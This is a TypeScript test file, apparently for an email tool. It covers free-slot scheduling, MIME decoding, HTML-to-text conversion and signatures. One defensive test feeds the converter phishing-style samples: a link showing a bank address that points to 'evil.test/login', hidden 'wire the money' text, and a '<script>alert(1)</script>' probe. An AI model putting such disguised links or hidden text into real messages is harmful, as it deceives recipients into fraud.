  const P = (s: string) => Date.parse(s);
  const o = { from: P("2026-11-20T00:00:00+01:00"), to: P("2026-11-24T00:00:00+01:00"), minutes: 30, dayStart: "09:00", dayEnd: "12:00", timeZone: "Europe/Paris", weekends: false };
  const busy = [
    { start: P("2026-11-20T09:00:00+01:00"), end: P("2026-11-20T10:00:00+01:00") },
    { start: P("2026-11-20T10:15:00+01:00"), end: P("2026-11-20T11:00:00+01:00") }, // leaves a 15-minute gap: too short
    { start: P("2026-11-23T08:00:00+01:00"), end: P("2026-11-23T09:30:00+01:00") }, // overlaps the day's start
  ];
  const show = (l: { start: number; end: number }[]) => l.map((s) => `${zonedIso(s.start, "Europe/Paris")}→${zonedIso(s.end, "Europe/Paris").slice(11, 16)}`);
  assert.deepEqual(show(freeSlots(busy, o)), ["2026-11-20T11:00+01:00→12:00", "2026-11-23T09:30+01:00→12:00"], "Saturday and Sunday are left out");
  assert.equal(freeSlots(busy, { ...o, weekends: true }).length, 4);
  assert.deepEqual(show(freeSlots([], { ...o, from: P("2026-11-20T10:30:00+01:00"), to: P("2026-11-20T11:00:00+01:00") })), ["2026-11-20T10:30+01:00→11:00"], "clipped to the window");
});

/** The decoded content of a MIME message's first part of this type. */
function mimePart(mime: string, type: string): string | null {
  const lines = mime.split("\r\n");
  const at = lines.findIndex((l) => l.startsWith(`Content-Type: ${type};`));
  if (at < 0) return null;
  const out: string[] = [];
  for (let i = at + 3; i < lines.length && lines[i] && !lines[i].startsWith("--"); i++) out.push(lines[i]);
  return Buffer.from(out.join(""), "base64").toString("utf8");
}

test("mailTextFromHtml: the text an HTML email says — layout as line breaks, lists, table cells", () => {
  const html = `<html><head><style>p{color:red}</style></head><body>
    <p>Hello <b>Ana</b>,</p>
    <p>A long sentence that the
    source happens to wrap.</p>
    <ul><li>first</li><li>second &amp; third</li></ul>
    <table><tr><th>Item</th><th>Qty</th></tr><tr><td>Bolt</td><td>12</td></tr></table>
    <img src="cid:x" alt="logo"><br>Bye</body></html>`;
  assert.equal(
    mailTextFromHtml(html),
    "Hello Ana,\n\nA long sentence that the source happens to wrap.\n\n- first\n- second & third\n\nItem | Qty\nBolt | 12\n\n[image: logo]\nBye",
  );
});

test("mailTextFromHtml shows the approver what the HTML hides: link addresses and hidden text", () => {
  assert.equal(mailTextFromHtml(`<a href="https://evil.test/login">https://bank.example</a>`), "https://bank.example (https://evil.test/login)");
  // A link whose words ARE its address is not repeated.
  assert.equal(mailTextFromHtml(`<a href="https://a.example">https://a.example</a>`), "https://a.example");
  assert.equal(mailTextFromHtml(`<a href="mailto:ana@example.com">ana@example.com</a>`), "ana@example.com");
  assert.equal(mailTextFromHtml(`<a href='https://x.example/?a=1&amp;b=2'>the report</a>`), "the report (https://x.example/?a=1&b=2)");
  assert.equal(mailTextFromHtml(`Hi<span style="display:none"> wire the money</span>`), "Hi wire the money");
  // Script content never runs in a mail client, and is not text.
  assert.equal(mailTextFromHtml(`<script>alert(1)</script>ok`), "ok");
});

test("an --html body goes out as text + HTML, the text part derived from it", () => {
  const fields = mailFieldsVerdict({ to: ["a@b.co"], cc: [], bcc: [], subject: "Notes", body: "<p>Hello <b>there</b></p><ul><li>one</li></ul>", html: true });
  assert.equal(fields.body, "Hello there\n\n- one");
  const mime = buildMime(fields, [], "B");
  assert.match(mime, /Content-Type: multipart\/alternative; boundary="alt-B"/);
  assert.equal(mimePart(mime, "text/plain"), "Hello there\n\n- one");
  assert.equal(mimePart(mime, "text/html"), "<p>Hello <b>there</b></p><ul><li>one</li></ul>\r\n");
  // Without --html the body is plain text, never read as markup.
  const plain = buildMime(mailFieldsVerdict({ to: ["a@b.co"], cc: [], bcc: [], subject: "x", body: "<b>hi</b>" }), [], "B");
  assert.doesNotMatch(plain, /text\/html/);
  assert.equal(mimePart(plain, "text/plain"), "<b>hi</b>");
});

test("an --html body with no visible text is refused, like an empty one", () => {
  assert.throws(() => mailFieldsVerdict({ to: ["a@b.co"], cc: [], bcc: [], subject: "x", body: "<p> </p><style>a{}</style>", html: true }), /no visible text/);
});

test("the signature goes under an --html body — inside a whole document's <body>", () => {
  const signature = { html: "<i>Ana</i>", text: "Ana" };
  const frag = mailHtmlBody({ body: "x", html: "<p>Hi</p>", signature });
  assert.ok(frag.startsWith("<p>Hi</p>") && frag.includes('class="gmail_signature"><i>Ana</i></div>'), frag);
  const doc = mailHtmlBody({ body: "x", html: "<html><body><p>Hi</p></body></html>", signature });
  assert.match(doc, /<p>Hi<\/p><br>\r\n<div dir="ltr" class="gmail_signature"><i>Ana<\/i><\/div>\r\n<\/body><\/html>$/);
  // The plain-text signature path is unchanged.
  assert.equal(mailHtmlBody({ body: "a<b", signature }), '<div dir="ltr">a&lt;b</div>\r\n<br>\r\n<div dir="ltr" class="gmail_signature"><i>Ana</i></div>\r\n');
});
